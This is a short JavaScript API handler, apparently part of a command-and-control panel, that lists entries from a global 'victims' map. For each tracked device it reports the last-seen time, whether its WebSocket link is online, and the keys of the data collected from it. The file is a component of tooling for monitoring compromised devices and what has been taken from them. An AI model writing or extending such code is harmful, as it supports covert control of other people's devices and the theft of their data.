// api/devices.js
export default function handler(req, res) {
  // Access the global victims map
  const victims = global.__victims || new Map();
  
  const devices = Array.from(victims.entries()).map(([id, v]) => ({
    id,
    lastSeen: new Date(v.lastSeen).toISOString(),
    online: !!(v.ws && v.ws.readyState === 1),
    dataKeys: Object.keys(v.data)
  }));
  
  res.status(200).json(devices);
}
